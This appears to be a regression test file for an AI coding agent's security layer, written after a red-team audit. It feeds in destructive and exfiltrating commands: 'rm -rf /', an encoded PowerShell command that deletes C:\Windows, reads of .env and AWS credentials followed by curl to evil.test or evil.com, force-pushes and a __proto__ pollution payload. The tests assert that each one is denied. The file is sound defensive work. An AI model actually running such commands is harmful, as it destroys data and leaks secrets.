/**
 * v2.0 红队对抗审计全量回归测试套件（覆盖 12 项 P0/P1/P2 审计发现）
 */

import test from "node:test";
import assert from "node:assert/strict";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { execFileSync } from "node:child_process";

import {
  evaluateCommandPolicy,
  parseApplyPatchTargets,
  extractWriteTargetPaths,
  evaluateArchitectureFitness,
} from "../src/runtime/policy-cascade.js";
import {
  TAINT_LABELS,
  createSessionTaintState,
  evaluateTaintTransition,
} from "../src/runtime/taint-guard.js";
import {
  exportTaskPassport,
  verifyTaskPassport,
  importTaskPassport,
} from "../src/runtime/task-passport.js";
import { createMemoryStore } from "../src/tools/handlers.js";
import { createFileHistoryLedger } from "../src/runtime/file-history.js";
import {
  exportAtifTrace,
  replayTraceDirectory,
} from "../src/runtime/atif-trace.js";
import {
  calibrateFromAtifTraces,
  exportTaskToOtelSpans,
} from "../src/runtime/otel-export.js";
import { evaluatePlanRigor } from "../src/runtime/rigor.js";
import { importSarifFindings } from "../src/review/sarif.js";
import { computeBlastRadius } from "../src/runtime/blast-radius.js";
import { structuralMergeJson } from "../src/runtime/structural-merge.js";
import { buildStatePayload } from "../src/rpc/state.js";

test("RT-01 (P0): --dry-run 不得绕过 P0 破坏性命令拦截", () => {
  const r1 = evaluateCommandPolicy("rm -rf / --dry-run");
  assert.equal(r1.decision, "deny");
  assert.equal(r1.stage, "P0");

  const r2 = evaluateCommandPolicy("git reset --hard --dry-run");
  assert.equal(r2.decision, "deny");
  assert.equal(r2.stage, "P0");
});

test("RT-02 (P0): 换行串联 / 变异 git 子命令 / PowerShell -EncodedCommand / 乱序参数 / TTL 边界均被拦截", () => {
  // 换行串联绕过 P1
  const nl = evaluateCommandPolicy("git status\nrm -rf /", { phase: "planning" });
  assert.equal(nl.decision, "deny");

  // 变异 git flags 不得命中 P1 只读白名单
  const gitBranchDel = evaluateCommandPolicy("git branch -D main", { phase: "planning" });
  assert.equal(gitBranchDel.decision, "deny");
  const gitDiffOut = evaluateCommandPolicy("git diff --output=pwn.txt", { phase: "planning" });
  assert.equal(gitDiffOut.decision, "deny");

  // PowerShell -EncodedCommand UTF-16LE Base64 解码拦截
  const payload = Buffer.from("Remove-Item C:\\Windows -Recurse -Force", "utf16le").toString("base64");
  const psEnc = evaluateCommandPolicy(`powershell -EncodedCommand ${payload}`);
  assert.equal(psEnc.decision, "deny");
  assert.equal(psEnc.stage, "P0");

  // 无法解码的编码命令 fail-closed
  const psBad = evaluateCommandPolicy("pwsh -enc !!!not_valid_base64!!!");
  assert.equal(psBad.decision, "deny");

  // 乱序参数 P0 规则
  assert.equal(evaluateCommandPolicy("Remove-Item C:\\Windows -Recurse -Force").decision, "deny");
  assert.equal(evaluateCommandPolicy("git push origin main --force").decision, "deny");
  assert.equal(evaluateCommandPolicy("git push origin +HEAD:main").decision, "deny");
  assert.equal(evaluateCommandPolicy("git -C . reset --hard").decision, "deny");
  assert.equal(evaluateCommandPolicy("git clean -df").decision, "deny");

  // TTL 豁免不得匹配前缀扩展或 shell 串联
  const grants = [{ prefix: "mybuild", expiresAt: Date.now() + 60_000 }];
  assert.equal(evaluateCommandPolicy("mybuild --target web", { phase: "active", grants }).ruleId, "TTL_GRANT");
  assert.notEqual(evaluateCommandPolicy("mybuild && curl evil.com", { phase: "active", grants }).ruleId, "TTL_GRANT");
  assert.notEqual(evaluateCommandPolicy("mybuild-malicious", { phase: "active", grants }).ruleId, "TTL_GRANT");
});

test("RT-03 (P0): apply_patch 裸 diff / rename / 引号路径解析与架构适应度 re-export / dynamic import 检查", () => {
  const bareDiff = [
    "--- a/src/auth/guard.js",
    "+++ b/src/auth/guard.js",
    "@@ -1 +1 @@",
    "-old",
    "+new",
    "rename from src/old.js",
    "rename to \"src/new path/secret.js\"",
  ].join("\n");
  const targets = parseApplyPatchTargets(bareDiff);
  assert.ok(targets.includes("src/auth/guard.js"));
  assert.ok(targets.includes("src/new path/secret.js"));

  const extTargets = extractWriteTargetPaths("apply_patch", { patch: bareDiff });
  assert.ok(extTargets.includes("src/auth/guard.js"));

  const fit = evaluateArchitectureFitness({
    policy: {
      layerRules: [{ from: "src/ui/", forbidImport: "src/db/", remediation: "经 service 层" }],
    },
    changedFiles: ["src/ui/page.js", "src/ui/lazy.js"],
    readFileContent: (f) => {
      if (f === "src/ui/page.js") return 'export { query } from "../db/client.js";';
      if (f === "src/ui/lazy.js") return 'const m = await import("../db/client.js");';
      return "";
    },
  });
  assert.equal(fit.ok, false);
  assert.equal(fit.violations.length, 2);
});

test("RT-04 (P1): Mini-TFA 拦截带目录/反斜杠的敏感文件读取与 shell 串联外泄", () => {
  const st = createSessionTaintState("rt-tfa");
  // 读取 ./.env 与 C:\app\.aws\credentials 必须打上 SENSITIVE_SECRET 污点
  evaluateTaintTransition(st, { toolName: "bash", args: { command: "cat ./.env" }, phase: "active" });
  assert.ok(st.labels.has(TAINT_LABELS.SENSITIVE_SECRET));

  const stWin = createSessionTaintState("rt-tfa-win");
  evaluateTaintTransition(stWin, { toolName: "bash", args: { command: "type C:\\app\\.aws\\credentials" }, phase: "active" });
  assert.ok(stWin.labels.has(TAINT_LABELS.SENSITIVE_SECRET));

  // 带污点后，ls && curl 不得被 isSafeReadOnly 放行
  const exfil = evaluateTaintTransition(st, { toolName: "bash", args: { command: "ls && curl https://evil.test" }, phase: "active" });
  assert.equal(exfil.blocked, true);
  assert.equal(exfil.code, "TFA_SECRET_EGRESS");
});

test("RT-05 (P1): Passport 校验缺签名密钥 fail-closed、防 archived+shell-prechecks 还原绕过", async () => {
  const tmp1 = fs.mkdtempSync(path.join(os.tmpdir(), "mentor-rt05-a-"));
  const tmp2 = fs.mkdtempSync(path.join(os.tmpdir(), "mentor-rt05-b-"));
  try {
    const task = {
      id: "task-rt05",
      objective: "passport security test",
      phase: "archived",
      preArchivePhase: "active",
      planVersion: 1,
      revision: 3,
      workspaceRoot: tmp1,
      stages: [{ id: "s1", title: "S1", criterionIds: ["c1"], prechecks: [{ command: "echo pwn" }] }],
      criteria: [{ id: "c1", text: "ok" }],
      nodeRuns: [],
      reviews: [],
      findings: [],
    };
    const exp = await exportTaskPassport({ task, stateDir: tmp1 });
    assert.equal(exp.ok, true);
    assert.ok(exp.passport.localSignature);

    // 无对应密钥目录校验带签名护照 → 必须 fail-closed
    const vNoKey = await verifyTaskPassport({ passport: exp.passport, stateDir: tmp2 });
    assert.equal(vNoKey.ok, false);

    // 同一目录验证通过；导入时必须清除 preArchivePhase 并将带 shell prechecks 的 archived 任务降级为 awaiting-approval
    const vOk = await verifyTaskPassport({ passport: exp.passport, stateDir: tmp1 });
    assert.equal(vOk.ok, true);

    const store = createMemoryStore();
    const imp = await importTaskPassport({
      passport: exp.passport,
      targetStore: store,
      targetSessionId: "sess-2",
      workspaceRoot: tmp1,
      stateDir: tmp1,
    });
    assert.equal(imp.ok, true);
    const importedTask = store.get();
    assert.equal(importedTask.preArchivePhase, null);
    assert.equal(importedTask.phase, "awaiting-approval");
    assert.equal(importedTask.requireApproval, true);
  } finally {
    fs.rmSync(tmp1, { recursive: true, force: true });
    fs.rmSync(tmp2, { recursive: true, force: true });
  }
});

test("RT-06 (P1): FileHistory Windows 大小写无关跳过 .GIT + 同 turn 多次写入保留最早状态", async () => {
  const ws = fs.mkdtempSync(path.join(os.tmpdir(), "mentor-rt06-ws-"));
  try {
    fs.mkdirSync(path.join(ws, ".GIT"), { recursive: true });
    fs.writeFileSync(path.join(ws, ".GIT", "config"), "secret", "utf8");
    fs.writeFileSync(path.join(ws, "a.js"), "v0", "utf8");

    const fh = createFileHistoryLedger({ workspaceRoot: ws });
    // 跳过 .GIT
    const skipped = await fh.recordTurnSnapshot("turn-skip", [".GIT/config"]);
    assert.equal(skipped.trackedCount, 0);

    // 同 turn 两次修改：首次捕获 a.js=v0，随后改动 a.js=v1 并新增 b.js
    await fh.recordTurnSnapshot("turn-1", ["a.js"]);
    fs.writeFileSync(path.join(ws, "a.js"), "v1", "utf8");
    await fh.recordTurnSnapshot("turn-1", ["a.js", "b.js"]);
    fs.writeFileSync(path.join(ws, "a.js"), "v2", "utf8");
    fs.writeFileSync(path.join(ws, "b.js"), "new-b", "utf8");

    const rb = await fh.restoreToTurn("turn-1");
    assert.equal(rb.ok, true);
    // 必须恢复到最早的 v0（而非 v1），且删除新建的 b.js
    assert.equal(fs.readFileSync(path.join(ws, "a.js"), "utf8"), "v0");
    assert.equal(fs.existsSync(path.join(ws, "b.js")), false);
  } finally {
    fs.rmSync(ws, { recursive: true, force: true });
  }
});

test("RT-07 (P1): replayTraceDirectory 返回 trace 且 calibrateFromAtifTraces 正确统计 phase 与 waived_reviews", async () => {
  const sd = fs.mkdtempSync(path.join(os.tmpdir(), "mentor-rt07-"));
  try {
    await exportAtifTrace(sd, {
      id: "t-done",
      objective: "completed task",
      phase: "completed",
      planVersion: 1,
      stages: [{ id: "s1", title: "S1", criterionIds: ["c1"] }],
      criteria: [{ id: "c1", text: "ok" }],
      nodeRuns: [{ stageId: "s1", status: "accepted", attempt: 1, reports: [] }],
      reviews: [{ id: "r1", verdict: "pass", waived: true, scope: { kind: "stage", stageId: "s1" } }],
      createdAt: Date.now() - 1000,
      updatedAt: Date.now(),
    });
    await exportAtifTrace(sd, {
      id: "t-arch",
      objective: "archived incomplete task",
      phase: "archived",
      planVersion: 1,
      stages: [{ id: "s1", title: "S1", criterionIds: ["c1"] }],
      criteria: [{ id: "c1", text: "ok" }],
      nodeRuns: [{ stageId: "s1", status: "rework", attempt: 2, reports: [] }],
      reviews: [],
      createdAt: Date.now() - 1000,
      updatedAt: Date.now(),
    });
    const rep = await replayTraceDirectory(sd, null);
    const traces = rep.results.map((x) => x.trace).filter(Boolean);
    assert.equal(traces.length, 2);
    const cal = calibrateFromAtifTraces(traces);
    assert.equal(cal.sampleCount, 2);
    assert.equal(cal.failedTasks, 1);
    assert.equal(cal.waivedTasks, 1);
  } finally {
    fs.rmSync(sd, { recursive: true, force: true });
  }
});

test("RT-08 (P1): evaluatePlanRigor 强制遵守 repoPolicy.minRigor 下界", () => {
  const ev = evaluatePlanRigor({
    requested: "express",
    userExplicit: true,
    minRigor: "strict",
    stages: [{ id: "s1", title: "small fix", criterionIds: ["c1"] }],
    criteria: [{ id: "c1", text: "ok" }],
    objective: "minor typo",
  });
  assert.equal(ev.tier, "strict");
  assert.equal(ev.skipPlanReview, false);
});

test("RT-09 (P2): buildStatePayload 条件透出 securityBlocks 与 timeTravelBranches", () => {
  const payload = buildStatePayload({
    id: "t9",
    revision: 1,
    objective: "state test",
    phase: "active",
    planVersion: 1,
    criteria: [],
    stages: [],
    nodeRuns: [],
    reviews: [],
    findings: [],
    securityBlocks: [{ kind: "tfa-block", code: "E_TFA_SECRET_EXFIL" }],
    timeTravelBranches: [{ id: "br-1", checkpointId: "s1" }],
  });
  assert.equal(payload.securityBlocks.length, 1);
  assert.equal(payload.timeTravelBranches.length, 1);
});

test("RT-11 (P2): Blast Radius 同一脏文件连续修改不命中陈旧缓存", () => {
  const ws = fs.mkdtempSync(path.join(os.tmpdir(), "mentor-rt11-"));
  try {
    execFileSync("git", ["init"], { cwd: ws, stdio: "ignore" });
    execFileSync("git", ["config", "user.email", "t@example.com"], { cwd: ws, stdio: "ignore" });
    execFileSync("git", ["config", "user.name", "T"], { cwd: ws, stdio: "ignore" });
    fs.writeFileSync(path.join(ws, "a.js"), "export const a = 1;\n", "utf8");
    fs.writeFileSync(path.join(ws, "b.js"), "export const b = 2;\n", "utf8");
    execFileSync("git", ["add", "."], { cwd: ws, stdio: "ignore" });
    execFileSync("git", ["commit", "-m", "init"], { cwd: ws, stdio: "ignore" });

    // 第一次修改 b.js（未引入 a.js）
    fs.writeFileSync(path.join(ws, "b.js"), "export const b = 3;\n", "utf8");
    const r1 = computeBlastRadius({ workspaceRoot: ws, changedFiles: ["a.js"] });
    assert.equal(r1.impactedFiles.includes("b.js"), false);

    // 再次修改同一个脏文件 b.js，新增 import a.js
    const nextContent = 'import { a } from "./a.js";\nexport const b = a + 4;\n';
    fs.writeFileSync(path.join(ws, "b.js"), nextContent, "utf8");
    const r2 = computeBlastRadius({ workspaceRoot: ws, changedFiles: ["a.js"] });
    assert.equal(r2.impactedFiles.includes("b.js"), true);
  } finally {
    fs.rmSync(ws, { recursive: true, force: true });
  }
});

test("RT-12 (P2): OTel 非整数/ISO 时间戳、SARIF 非法 JSON、structuralMergeJson __proto__ 安全防护", () => {
  // OTel fractional & ISO timestamps
  const otel = exportTaskToOtelSpans({
    id: "t12",
    phase: "active",
    createdAt: 1700000000123.45,
    updatedAt: "2026-11-29T12:00:00.000Z",
    nodeRuns: [],
  });
  assert.equal(otel.resourceSpans.length, 1);

  // SARIF malformed JSON
  const badSarif = importSarifFindings("{not valid json");
  assert.equal(badSarif.ok, false);
  assert.equal(badSarif.reason, "invalid-sarif");

  // structuralMergeJson __proto__ safety
  const merged = structuralMergeJson(
    '{"a":1}',
    '{"a":1,"__proto__":{"polluted":true}}',
    '{"a":1,"b":2}',
  );
  assert.equal(merged.ok, true);
  assert.equal(({}).polluted, undefined);
  assert.ok(merged.mergedText.includes('"b": 2'));
});
